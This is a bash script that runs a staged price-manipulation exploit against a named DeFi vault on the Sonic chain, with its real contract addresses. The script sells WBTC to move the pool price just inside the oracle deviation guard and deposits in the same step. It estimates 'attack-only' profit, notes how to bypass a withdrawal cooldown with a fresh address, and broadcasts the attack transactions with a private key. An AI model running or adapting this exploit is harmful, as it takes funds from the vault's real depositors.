#!/usr/bin/env bash
# EX-28 Metropolis DLMM Vaults guarded runner. NO-GO at live state: operator rebalance gate.
# Default = preflight + forge script simulation (NO broadcast).
# Broadcast only with CONFIRM_BROADCAST=YES after all preflight gates pass.
set -euo pipefail

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$DIR"

: "${RPC_URL:?set RPC_URL (Sonic RPC endpoint; no key-bearing URLs in files)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY (funded EOA key; never commit)}"
: "${STAGE:?set STAGE=1 (atomic manipulate+deposit), 2 (queue), or 3 (redeem after operator rebalance)}"

VAULT=0xfE072C9cAA8C01FFD21eC4534E6d07F42c6c036B
STRAT=0xA4bbA2e13b694b4001F9c27Fed821cad93B78194
WBTC=0x0555E30da8f98308EdB960aa94C0Db47230d2B9c
USSD=0x000000000eCcFf26B795F73fb0A70d48da657fEf
LENS=0x189F3FAEE49F744b76dC0B2549a20146E836aa37
EXPECTED_VAULT_SHA256=e55956c65631751705d8e33fb51f54f6cfa489a2cedade39a9ec92479859a30e
MIN_PROFIT_USD="${MIN_PROFIT_USD:-5}"

echo "[1/8] chain-id check"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "146" ]; then echo "ABORT: chain-id $CHAIN_ID != 146"; exit 1; fi

echo "[2/8] vault bytecode hash check"
CODE="$(cast code "$VAULT" --rpc-url "$RPC_URL")"
HASH="$(printf '%s' "${CODE#0x}" | xxd -r -p | sha256sum | awk '{print $1}')"
if [ "$HASH" != "$EXPECTED_VAULT_SHA256" ]; then echo "ABORT: vault bytecode hash changed: $HASH"; exit 1; fi

echo "[3/8] vault/strategy common guards"
PAUSED="$(cast call "$VAULT" 'isDepositsPaused()(bool)' --rpc-url "$RPC_URL")"
FLAGGED="$(cast call "$VAULT" 'isFlaggedForShutdown()(bool)' --rpc-url "$RPC_URL")"
STRAT_NOW="$(cast call "$VAULT" 'getStrategy()(address)' --rpc-url "$RPC_URL")"
CHECK="$(cast call "$VAULT" 'checkPriceInDeviation()(bool)' --rpc-url "$RPC_URL")"
if [ "$FLAGGED" != "false" ]; then echo "ABORT: vault flagged for shutdown"; exit 1; fi
if [ "${STRAT_NOW,,}" != "${STRAT,,}" ]; then echo "ABORT: strategy mismatch ($STRAT_NOW)"; exit 1; fi
echo "paused=$PAUSED flagged=$FLAGGED checkPriceInDeviation=$CHECK"
if [ "$STAGE" = "1" ] && [ "$PAUSED" != "false" ]; then echo "ABORT: deposits paused"; exit 1; fi
if [ "$STAGE" = "1" ] && [ "$CHECK" != "true" ]; then echo "ABORT: checkPriceInDeviation=false (oracle/TWAP guard blocks deposit)"; exit 1; fi

SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
echo "sender=$SENDER"

if [ "$STAGE" = "1" ]; then
  : "${DEPOSIT_USSD:?set DEPOSIT_USSD in wei (within-budget tested size 300000000000000000000 = 300 USSD)}"
  SELL_SATS="${WBTC_SELL_SATS:-9000}"
  MIN_SHARES="${MIN_SHARES:-0}"
  echo "[4/8] Stage-1 balances / oracle"
  BAL_U="$(cast call "$USSD" 'balanceOf(address)(uint256)' "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')"
  BAL_W="$(cast call "$WBTC" 'balanceOf(address)(uint256)' "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')"
  BAL_S="$(cast balance "$SENDER" --rpc-url "$RPC_URL")"
  echo "USSD=$BAL_U (need $DEPOSIT_USSD) WBTC_sats=$BAL_W (need $SELL_SATS) S_wei=$BAL_S"
  if python3 - "$BAL_U" "$DEPOSIT_USSD" <<'PY'
import sys
sys.exit(0 if int(sys.argv[1]) < int(sys.argv[2]) else 1)
PY
  then echo "ABORT: insufficient USSD (acquire on Metropolis USSD/USDC pair or other liquidity)"; exit 1; fi
  if python3 - "$BAL_W" "$SELL_SATS" <<'PY'
import sys
sys.exit(0 if int(sys.argv[1]) < int(sys.argv[2]) else 1)
PY
  then echo "ABORT: insufficient WBTC (bridge via Relay or acquire); remember 9050+ sats reverts PriceDeviation at pin"; exit 1; fi
  if python3 - "$BAL_S" <<'PY'
import sys
sys.exit(0 if int(sys.argv[1]) >= 10**15 else 1)
PY
  then echo "ABORT: sender S balance < 0.001 S (gas dust)"; exit 1; fi
  # approximate attack-only net using live vault balances + lens, assuming max 4.3% guard-passing drop
  X_SATS="$(cast call "$VAULT" 'getBalances()(uint256,uint256)' --rpc-url "$RPC_URL" | sed -n '1p' | awk '{print $1}')"
  Y_WEI="$(cast call "$VAULT" 'getBalances()(uint256,uint256)' --rpc-url "$RPC_URL" | sed -n '2p' | awk '{print $1}')"
  PW="$(cast call "$LENS" 'getTokenPriceNative(address)(uint256)' "$WBTC" --rpc-url "$RPC_URL" | awk '{print $1}')"
  PU="$(cast call "$LENS" 'getTokenPriceNative(address)(uint256)' "$USSD" --rpc-url "$RPC_URL" | awk '{print $1}')"
  EST="$(python3 - "$X_SATS" "$Y_WEI" "$PW" "$PU" "$DEPOSIT_USSD" <<'PY'
import sys
from decimal import Decimal, getcontext
getcontext().prec = 50
x_sats, y_wei, pw, pu, d = map(Decimal, sys.argv[1:6])
fair = pw * Decimal(10**18) / pu  # USSD wei per 1 WBTC
xval = x_sats * fair / Decimal(10**8)
V = xval + y_wei
Delta = Decimal('0.043') * xval  # 9570 bps live max guard-passing drop (can be less if TWAP gap shifts)
r = Decimal('0.05') / Decimal(365)
net = (1 - r) * Delta * d / (V - Delta + d) - r * d
print(float(net / Decimal(10**18)))
PY
)"
  echo "estimated attack-only net (assumes 4.3% drop, 1-day-max fee, before bridge/exit): \$$EST"
  if python3 - "$EST" "$MIN_PROFIT_USD" <<'PY'
import sys
sys.exit(0 if float(sys.argv[1]) < float(sys.argv[2]) else 1)
PY
  then echo "ABORT: estimated attack-only net \$$EST < MIN_PROFIT_USD \$$MIN_PROFIT_USD"; exit 1; fi
elif [ "$STAGE" = "2" ]; then
  echo "[4/8] Stage-2 queue preflight (cooldown bypass requires helper deposit on fresh address; else wait 600s)"
  SHARES="$(cast call "$VAULT" 'balanceOf(address)(uint256)' "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')"
  if [ "$SHARES" = "0" ]; then echo "ABORT: sender has no vault shares"; exit 1; fi
  echo "shares=$SHARES"
  cast call "$VAULT" 'queueWithdrawal(uint256,address)(uint256)' "$SHARES" "$SENDER" --from "$SENDER" --rpc-url "$RPC_URL" >/dev/null 2>&1 \
    || { echo "ABORT: queueWithdrawal simulation reverts (likely 600s cooldown for direct depositor; wait 600s or use fresh EOA)"; exit 1; }
elif [ "$STAGE" = "3" ]; then
  : "${ROUND:?set ROUND (uint from Stage-2 logs)}"
  echo "[4/8] Stage-3 redeem preflight (requires operator rebalance; no permissionless trigger)"
  CUR="$(cast call "$VAULT" 'getCurrentRound()(uint256)' --rpc-url "$RPC_URL" | awk '{print $1}')"
  echo "currentRound=$CUR redeemRound=$ROUND"
  if python3 - "$CUR" "$ROUND" <<'PY'
import sys
sys.exit(0 if int(sys.argv[1]) <= int(sys.argv[2]) else 1)
PY
  then echo "ABORT: queued withdrawal not executed yet. Wait for strategy operator 0x0F25... (or defaultOperator Safe) to call rebalance; unable to manufacture permissionlessly."; exit 1; fi
  cast call "$VAULT" 'getRedeemableAmounts(uint256,address)(uint256,uint256)' "$ROUND" "$SENDER" --rpc-url "$RPC_URL" | tee /tmp/ex28_redeemable.$$
  if grep -qE '^0(\s|$)' /tmp/ex28_redeemable.$$ && [ "$(grep -cE '^0(\s|$)' /tmp/ex28_redeemable.$$)" -ge 2 ]; then rm -f /tmp/ex28_redeemable.$$; echo "ABORT: nothing redeemable"; exit 1; fi
  rm -f /tmp/ex28_redeemable.$$
else
  echo "ABORT: STAGE must be 1, 2 or 3"; exit 1
fi

echo "[5/8] broadcast confirmation gate"
if [ "${CONFIRM_BROADCAST:-NO}" != "YES" ]; then
  echo "DRY-RUN (default): forge script simulation only, no transactions broadcast."
  echo "Set CONFIRM_BROADCAST=YES (and MIN_SHARES>0 for Stage 1) to broadcast."
  forge script Ex28Attack.s.sol:Ex28Attack -vvvv --rpc-url "$RPC_URL"
  exit 0
fi
if [ "$STAGE" = "1" ] && { [ "${MIN_SHARES:-0}" = "0" ] || [ -z "${MIN_SHARES:-}" ]; }; then echo "ABORT: set nonzero MIN_SHARES before broadcast"; exit 1; fi
if [ "$STAGE" = "1" ] && [ "${WBTC_SELL_SATS:-9000}" -gt 9500 ]; then echo "ABORT: WBTC_SELL_SATS > 9500 likely fails 5% TWAP deviation guard at live state"; exit 1; fi

echo "[6/8] BROADCASTING stage $STAGE"
forge script Ex28Attack.s.sol:Ex28Attack -vvvv --rpc-url "$RPC_URL" --broadcast
